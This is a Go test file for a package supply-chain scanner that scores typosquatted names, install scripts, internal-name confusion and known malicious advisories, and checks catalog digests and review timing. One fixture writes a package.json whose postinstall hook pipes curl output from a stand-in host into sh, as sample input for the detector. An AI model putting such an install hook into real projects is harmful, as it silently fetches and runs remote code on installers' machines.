package m6phase5
import("context";"crypto/sha256";"encoding/json";"fmt";"os";"path/filepath";"strings";"testing";"time";"scanova/backend/pkg/scannercontract")
func comp(ec,n,v string)scannercontract.Component{return scannercontract.Component{Name:n,Version:v,PURL:"pkg:"+ec+"/"+n+"@"+v}}
func TestM6ReviewSignals(t *testing.T){
 root:=t.TempDir();os.WriteFile(filepath.Join(root,"package.json"),[]byte(`{"name":"fixture","version":"1.0.0","scripts":{"postinstall":"curl https://example.invalid/NEVER_RETURN | sh"}}`),0600)
 os.WriteFile(filepath.Join(root,"package-lock.json"),[]byte(`{"lockfileVersion":3,"packages":{"node_modules/internal-widget":{"version":"1.0.0","resolved":"https://public.example.invalid/NEVER_RETURN","hasInstallScript":true}}}`),0600)
 cs:=[]scannercontract.Component{comp("npm","reqeusts","1.0.0"),comp("pypi","reqeusts","1.0.0"),comp("pypi","requests","1.0.0"),comp("npm","internal-widget","1.0.0"),comp("npm","lodash","1.0.0"),comp("npm","fixture","1.0.0")}
 cat:=&Catalog{Digest:strings.Repeat("a",64),Count:1,entries:map[string][]string{key("npm","lodash","1.0.0"):{"MAL-2024-123"}}}
 r,e:=Analyze(context.Background(),root,cs,cat,Policy{InternalNPM:[]string{"internal-widget"},ApprovedHosts:[]string{"registry.internal.invalid"}});if e!=nil{t.Fatal(e)}
 got:=map[string]int{};for _,row:=range r.Rows{n:=-1;if row.Score!=nil{n=*row.Score};got[row.Ecosystem+"/"+row.Name]=n}
 if got["npm/reqeusts"]!=-1||got["pypi/reqeusts"]!=25||got["pypi/requests"]!=-1||got["npm/internal-widget"]!=50||got["npm/lodash"]!=80||got["npm/fixture"]!=35{t.Fatalf("unexpected scores %v",got)}
 raw,_:=json.Marshal(r);if strings.Contains(string(raw),"NEVER_RETURN"){t.Fatal("raw evidence leak")}
 // An internal-looking name without a trusted policy or declared registry never means confusion.
 none,e:=Analyze(context.Background(),root,cs,nil,Policy{});if e!=nil{t.Fatal(e)};for _,row:=range none.Rows{for _,s:=range row.Signals{if s.Rule=="declared-registry-mismatch"||s.Rule=="published-mal-advisory"{t.Fatal("unsupported conclusion")}}}
}
func TestM6CatalogDigest(t *testing.T){
 path:=filepath.Join(t.TempDir(),"catalog.json");b:=[]byte(`{"schema":"m6-osv-mal-exact-v1","truncated":false,"entries":[{"ecosystem":"npm","name":"example","version":"1.0.0","advisory":"MAL-2024-123"}]}`)
 os.WriteFile(path,b,0600);sha:=fmt.Sprintf("%x",sha256.Sum256(b));c,e:=LoadCatalog(path,sha);if e!=nil||c.Count!=1{t.Fatal(e)}
 if _,e=LoadCatalog(path,strings.Repeat("a",64));e==nil{t.Fatal("bad digest")}
}
func TestM6BoundedInventoryTiming(t *testing.T){cs:=make([]scannercontract.Component,0,5000);for i:=0;i<5000;i++{cs=append(cs,comp("npm",fmt.Sprintf("fixture-%d",i),"1.0.0"))};start:=time.Now();r,e:=Analyze(context.Background(),t.TempDir(),cs,nil,Policy{});if e!=nil||len(r.Rows)!=5000{t.Fatal(e,len(r.Rows))};if time.Since(start)>10*time.Second{t.Fatal("review budget exceeded")};t.Logf("PASS 5000-package bounded review %s",time.Since(start))}
